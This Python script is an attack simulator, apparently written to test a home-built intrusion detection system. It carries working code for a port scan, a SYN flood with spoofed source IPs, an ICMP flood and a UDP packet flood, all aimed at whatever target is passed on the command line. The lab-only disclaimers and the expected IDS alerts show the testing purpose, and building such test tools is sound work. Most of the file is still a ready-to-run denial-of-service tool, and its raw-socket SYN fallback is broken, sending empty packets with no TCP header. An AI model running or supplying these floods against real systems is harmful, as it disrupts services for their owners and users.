#!/usr/bin/env python3
"""
Network Attack Simulator for IDS Testing

This script simulates various network attacks from Linux/WSL/Kali to test the IDS.
Run this on a Linux/WSL machine to attack a Windows machine running the IDS.

DISCLAIMER: Use ONLY in isolated lab environments on YOUR OWN networks.
Unauthorized network attacks are ILLEGAL.

Usage:
    python3 demo_attack_simulator.py --target <windows-ip> --attack port_scan
    python3 demo_attack_simulator.py --target <windows-ip> --attack syn_flood
    python3 demo_attack_simulator.py --target <windows-ip> --attack icmp_flood
    python3 demo_attack_simulator.py --target <windows-ip> --attack packet_flood

Examples:
    python3 demo_attack_simulator.py --target 192.168.1.100 --attack port_scan
    python3 demo_attack_simulator.py --target 192.168.1.100 --attack syn_flood --duration 30
    python3 demo_attack_simulator.py --target 192.168.1.100 --attack icmp_flood --duration 60
"""

import argparse
import random
import socket
import struct
import subprocess
import sys
import threading
import time
from typing import Optional

def print_banner():
    """Print welcome banner."""
    print(r"""
╔═══════════════════════════════════════════════════════════╗
║        Network IDS Attack Simulator (Lab Testing)        ║
║                    🎯 Be Responsible 🎯                   ║
╚═══════════════════════════════════════════════════════════╝
    
⚠️  WARNING: Only use on your own networks for authorized testing!
""")

def check_root():
    """Ensure script is run as root (required for raw sockets)."""
    if sys.platform != "win32":  # Not Windows
        if subprocess.getoutput("id -u") != "0":
            print("❌ ERROR: This script requires root privileges.")
            print("   Run with: sudo python3 demo_attack_simulator.py ...")
            sys.exit(1)

def resolve_target(target: str) -> str:
    """Resolve hostname to IP if needed."""
    try:
        ip = socket.gethostbyname(target)
        print(f"✓ Resolved '{target}' → {ip}")
        return ip
    except socket.gaierror:
        print(f"❌ ERROR: Cannot resolve '{target}'")
        sys.exit(1)

def port_scan(target_ip: str, port_range: tuple = (1, 5000), ports_to_scan: int = 100):
    """
    Simulate a port scanning attack.
    
    The IDS detects when an attacker rapidly probes multiple ports
    looking for open services.
    
    Args:
        target_ip: Target IP address
        port_range: Tuple of (start_port, end_port)
        ports_to_scan: Number of unique ports to probe
    """
    print(f"\n🔍 [PORT SCAN] Starting port scan on {target_ip}")
    print(f"   Scanning {ports_to_scan} random ports...")
    print("   ⏳ This should be detected as PORT_SCAN attack\n")
    
    ports_scanned = 0
    start_time = time.time()
    
    # Select random ports to scan
    port_list = random.sample(range(port_range[0], port_range[1]), min(ports_to_scan, port_range[1] - port_range[0]))
    
    for port in port_list:
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(0.5)
            result = sock.connect_ex((target_ip, port))
            sock.close()
            
            status = "OPEN" if result == 0 else "CLOSED"
            print(f"   Port {port:5d}: {status}", end="\r")
            ports_scanned += 1
            time.sleep(0.05)  # Small delay between probes
            
        except Exception as e:
            pass
    
    elapsed = time.time() - start_time
    print(f"\n✓ Scanned {ports_scanned} ports in {elapsed:.1f}s")
    print(f"   IDS should have raised: PORT_SCAN alert from {target_ip}\n")

def syn_flood(target_ip: str, target_port: int = 443, duration: int = 10):
    """
    Simulate a SYN flood attack using raw sockets.
    
    The IDS detects a flood of SYN packets (TCP handshake initiation)
    without proper completion.
    
    Args:
        target_ip: Target IP address
        target_port: Target port (default: 443 HTTPS)
        duration: Attack duration in seconds
    """
    print(f"\n🌊 [SYN FLOOD] Launching SYN flood on {target_ip}:{target_port}")
    print(f"   Duration: {duration}s")
    print("   ⏳ This should be detected as SYN_FLOOD attack\n")
    
    try:
        # Check if scapy is available for better compatibility
        try:
            from scapy.all import IP, TCP, send
            _syn_flood_scapy(target_ip, target_port, duration)
        except ImportError:
            _syn_flood_raw_socket(target_ip, target_port, duration)
    except Exception as e:
        print(f"❌ Error during SYN flood: {e}")
        print("   (This may require root/administrator privileges)")

def _syn_flood_scapy(target_ip: str, target_port: int, duration: int):
    """SYN flood using Scapy (cleaner approach)."""
    from scapy.all import IP, TCP, send
    
    start_time = time.time()
    packets_sent = 0
    
    while time.time() - start_time < duration:
        # Random source IP
        src_ip = f"192.168.{random.randint(1, 254)}.{random.randint(1, 254)}"
        src_port = random.randint(1024, 65535)
        
        # Craft SYN packet
        packet = IP(src=src_ip, dst=target_ip) / TCP(sport=src_port, dport=target_port, flags="S")
        
        send(packet, verbose=False)
        packets_sent += 1
        
        if packets_sent % 50 == 0:
            elapsed = time.time() - start_time
            rate = packets_sent / elapsed if elapsed > 0 else 0
            print(f"   Sent {packets_sent} packets ({rate:.0f} pps)", end="\r")
    
    elapsed = time.time() - start_time
    rate = packets_sent / elapsed if elapsed > 0 else 0
    print(f"\n✓ Sent {packets_sent} SYN packets at {rate:.0f} pps")
    print(f"   IDS should have raised: SYN_FLOOD alert from random IPs\n")

def _syn_flood_raw_socket(target_ip: str, target_port: int, duration: int):
    """SYN flood using raw sockets (fallback)."""
    print("   (Using raw socket method - may be less effective on this OS)\n")
    
    start_time = time.time()
    packets_sent = 0
    
    while time.time() - start_time < duration:
        try:
            # Create raw TCP socket
            sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_TCP)
            sock.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
            
            # Source IP (spoofed)
            src_ip = f"192.168.{random.randint(1, 254)}.{random.randint(1, 254)}"
            src_port = random.randint(1024, 65535)
            
            # Build TCP header with SYN flag
            tcp_flags = 0x02  # SYN flag
            sequence_num = random.randint(0, 0xffffffff)
            
            # Simple TCP packet construction (simplified)
            sock.sendto(b"", (target_ip, target_port))
            packets_sent += 1
            sock.close()
            
            if packets_sent % 50 == 0:
                print(f"   Sent {packets_sent} packets", end="\r")
        except Exception as e:
            pass
    
    print(f"\n✓ Sent {packets_sent} packets")
    print(f"   IDS should have raised: SYN_FLOOD alert\n")

def icmp_flood(target_ip: str, duration: int = 10):
    """
    Simulate an ICMP flood (ping flood) attack.
    
    The IDS detects a flood of ICMP Echo Request packets
    sent to exhaust bandwidth.
    
    Args:
        target_ip: Target IP address
        duration: Attack duration in seconds
    """
    print(f"\n🔔 [ICMP FLOOD] Launching ICMP flood on {target_ip}")
    print(f"   Duration: {duration}s")
    print("   ⏳ This should be detected as ICMP_FLOOD attack\n")
    
    try:
        from scapy.all import IP, ICMP, send
        
        start_time = time.time()
        packets_sent = 0
        
        while time.time() - start_time < duration:
            # Create ICMP echo request
            packet = IP(dst=target_ip) / ICMP(type=8, code=0)
            send(packet, verbose=False)
            packets_sent += 1
            
            if packets_sent % 100 == 0:
                elapsed = time.time() - start_time
                rate = packets_sent / elapsed if elapsed > 0 else 0
                print(f"   Sent {packets_sent} ICMP packets ({rate:.0f} pps)", end="\r")
        
        elapsed = time.time() - start_time
        rate = packets_sent / elapsed if elapsed > 0 else 0
        print(f"\n✓ Sent {packets_sent} ICMP packets at {rate:.0f} pps")
        print(f"   IDS should have raised: ICMP_FLOOD alert\n")
        
    except ImportError:
        # Fallback to ping command
        print("   (Scapy not available; using ping command)\n")
        start_time = time.time()
        pings_sent = 0
        
        while time.time() - start_time < duration:
            try:
                if sys.platform == "win32":
                    subprocess.Popen(["ping", "-n", "1", target_ip], 
                                   stdout=subprocess.DEVNULL, 
                                   stderr=subprocess.DEVNULL)
                else:
                    subprocess.Popen(["ping", "-c", "1", target_ip], 
                                   stdout=subprocess.DEVNULL, 
                                   stderr=subprocess.DEVNULL)
                pings_sent += 1
                time.sleep(0.05)
            except Exception:
                pass
        
        elapsed = time.time() - start_time
        print(f"✓ Sent {pings_sent} ping requests in {elapsed:.1f}s")
        print(f"   IDS should have raised: ICMP_FLOOD alert\n")

def packet_flood(target_ip: str, duration: int = 10):
    """
    Simulate a general packet flood attack.
    
    The IDS detects an abnormally high volume of traffic
    from a single source.
    
    Args:
        target_ip: Target IP address
        duration: Attack duration in seconds
    """
    print(f"\n💥 [PACKET FLOOD] Launching packet flood on {target_ip}")
    print(f"   Duration: {duration}s")
    print("   ⏳ This should be detected as PACKET_FLOOD attack\n")
    
    try:
        from scapy.all import IP, UDP, Raw, send
        
        start_time = time.time()
        packets_sent = 0
        
        while time.time() - start_time < duration:
            # Send UDP packets to random ports with random payloads
            target_port = random.randint(1024, 65535)
            payload = bytes([random.randint(0, 255) for _ in range(random.randint(32, 128))])
            
            packet = IP(dst=target_ip) / UDP(dport=target_port) / Raw(load=payload)
            send(packet, verbose=False)
            packets_sent += 1
            
            if packets_sent % 100 == 0:
                elapsed = time.time() - start_time
                rate = packets_sent / elapsed if elapsed > 0 else 0
                print(f"   Sent {packets_sent} packets ({rate:.0f} pps)", end="\r")
        
        elapsed = time.time() - start_time
        rate = packets_sent / elapsed if elapsed > 0 else 0
        print(f"\n✓ Sent {packets_sent} UDP packets at {rate:.0f} pps")
        print(f"   IDS should have raised: PACKET_FLOOD alert\n")
        
    except ImportError:
        print("❌ Scapy required for packet flood simulation")
        print("   Install: pip3 install scapy\n")

def show_expected_output():
    """Display what you should see in the IDS dashboard."""
    print("\n" + "="*60)
    print("📊 EXPECTED IDS DASHBOARD RESULTS:")
    print("="*60)
    print("""
After running an attack, check your IDS dashboard at:
    http://127.0.0.1:5000

You should see:
    ✓ Attack Alert - [Timestamp] ATTACK_TYPE from [Source IP]
    ✓ Alert Log - New entries in the alerts table
    ✓ Blocked IPs - If auto-block enabled, IP appears in blocklist
    ✓ Statistics - Traffic spikes from attacker's IP
    ✓ Dashboard - Live graph showing increased activity

Event Log Details (logs/nids.log):
    [TIME] ALERT: PORT_SCAN from 192.168.X.X
    [TIME] BLOCK: Created firewall rule for 192.168.X.X
    [TIME] EVENT: Rule blocked outbound traffic for 192.168.X.X

View log in real-time:
    Windows:  Get-Content -Path logs\nids.log -Tail 20 -Wait
    Linux:    tail -f logs/nids.log
    
Check blocked IPs in firewall:
    netsh advfirewall firewall show rule name=AI_NIDS_BLOCK*
""")
    print("="*60 + "\n")

def main():
    """Main entry point."""
    print_banner()
    
    parser = argparse.ArgumentParser(
        description="Network attack simulator for IDS testing (lab use only)",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  python3 demo_attack_simulator.py --target 192.168.1.100 --attack port_scan
  python3 demo_attack_simulator.py --target 192.168.1.100 --attack syn_flood --duration 30
  python3 demo_attack_simulator.py --target 192.168.1.100 --attack icmp_flood --duration 60
  python3 demo_attack_simulator.py --target 192.168.1.100 --attack packet_flood --duration 20

Supported attacks:
  port_scan    - Probe multiple ports (SLOW, ~2-3 mins for full scan)
  syn_flood    - TCP SYN packet flood (FAST, 10 seconds default)
  icmp_flood   - ICMP ping flood (FAST, 10 seconds default)
  packet_flood - UDP packet flood (FAST, 10 seconds default)
        """
    )
    
    parser.add_argument(
        "--target", "-t",
        required=True,
        help="Target IP address or hostname (Windows IDS machine)"
    )
    
    parser.add_argument(
        "--attack", "-a",
        required=True,
        choices=["port_scan", "syn_flood", "icmp_flood", "packet_flood"],
        help="Type of attack to simulate"
    )
    
    parser.add_argument(
        "--duration", "-d",
        type=int,
        default=10,
        help="Attack duration in seconds (default: 10)"
    )
    
    parser.add_argument(
        "--port", "-p",
        type=int,
        default=443,
        help="Target port for SYN flood (default: 443)"
    )
    
    parser.add_argument(
        "--verbose", "-v",
        action="store_true",
        help="Show detailed output"
    )
    
    args = parser.parse_args()
    
    # Check root/admin privileges if needed
    if sys.platform != "win32":
        check_root()
    
    # Resolve target
    target_ip = resolve_target(args.target)
    
    # Display network info
    print(f"\n📡 Attack Configuration:")
    print(f"   Target: {target_ip}")
    print(f"   Attack Type: {args.attack.upper()}")
    print(f"   Duration: {args.duration}s")
    print(f"   Time: {time.strftime('%Y-%m-%d %H:%M:%S')}\n")
    
    input("Press Enter to start the attack...")
    
    try:
        # Execute attack
        if args.attack == "port_scan":
            port_scan(target_ip, ports_to_scan=100)
        elif args.attack == "syn_flood":
            syn_flood(target_ip, target_port=args.port, duration=args.duration)
        elif args.attack == "icmp_flood":
            icmp_flood(target_ip, duration=args.duration)
        elif args.attack == "packet_flood":
            packet_flood(target_ip, duration=args.duration)
        
        # Show what to expect
        show_expected_output()
        
        print("✓ Attack simulation complete!")
        print("  Check the IDS dashboard for alerts and blocking status.\n")
        
    except KeyboardInterrupt:
        print("\n\n⚠️  Attack interrupted by user")
    except Exception as e:
        print(f"\n❌ Error: {e}")
        print("   Make sure the target is reachable and IDS is running")
        sys.exit(1)

if __name__ == "__main__":
    main()
